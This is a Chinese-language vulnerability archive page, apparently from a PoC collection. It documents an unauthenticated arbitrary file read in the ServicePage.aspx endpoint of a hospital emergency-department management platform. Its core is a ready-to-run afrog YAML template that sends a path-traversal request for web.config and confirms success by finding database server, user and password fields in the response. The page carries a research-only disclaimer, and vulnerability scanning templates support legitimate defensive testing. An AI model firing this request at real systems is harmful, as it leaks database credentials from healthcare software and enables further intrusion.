---
title: 'huhui-servicepage-fileread: 互慧-急诊综合管理平台-ServicePage.aspx-任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 互慧急诊综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huhui-servicepage-fileread.yaml
biupoc_url: https://poc.biu.life/ti/UAVpMhDxP71yWDKGH76iSI30d-HeQBa82CEGshqj3ZwIg4VnJPAhWUAbtLZfHWGVsvjbr1O06Xq_XP6T6oFtje3qu8oyyGtD-MSzaQFWhuuItFQEx4WXCJteg3f_GmxY7Sp1GuvvwGablWNwCRxZqDjKZI0dQAYPOmmvQow
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E4%BA%92%E6%85%A7%E8%BD%AF%E4%BB%B6/%E6%80%A5%E8%AF%8A%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0ServicePage.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8658.html
- https://github.com/Nriver/wy876-POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# huhui-servicepage-fileread: 互慧-急诊综合管理平台-ServicePage.aspx-任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UAVpMhDxP71yWDKGH76iSI30d-HeQBa82CEGshqj3ZwIg4VnJPAhWUAbtLZfHWGVsvjbr1O06Xq_XP6T6oFtje3qu8oyyGtD-MSzaQFWhuuItFQEx4WXCJteg3f_GmxY7Sp1GuvvwGablWNwCRxZqDjKZI0dQAYPOmmvQow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：互慧急诊综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

互慧-急诊综合管理平台 ServicePage.aspx 接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态

## PoC

```yaml
id: huhui-servicepage-fileread

info:
  name: 互慧-急诊综合管理平台-ServicePage.aspx-任意文件读取漏洞
  author: avic123
  severity: critical
  verified: true
  description: |-
    互慧-急诊综合管理平台 ServicePage.aspx 接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态
  reference:
    - https://cn-sec.com/archives/3589203.html
  tags: huhui,fileread
  created: 2025/01/07

rules:
  r0:
    request:
      method: GET
      path: /dcwriter/thirdpart/ServicePage.aspx?wasmres=./../web.config
    expression: >-
      response.status == 200 && response.body.bcontains(b'Server') && response.body.bcontains(b'Database') && response.body.bcontains(b'Uid') && response.body.bcontains(b'Pwd')
expression: r0()
```

独立文件：[`pocs/2025/2025_huhui-servicepage-fileread-互慧-急诊综合管理平台-servicepage-aspx-任意文件读取漏洞.yaml`](../../pocs/2025/2025_huhui-servicepage-fileread-互慧-急诊综合管理平台-servicepage-aspx-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huhui-servicepage-fileread.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E4%BA%92%E6%85%A7%E8%BD%AF%E4%BB%B6/%E6%80%A5%E8%AF%8A%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0ServicePage.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8658.html
- https://github.com/Nriver/wy876-POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
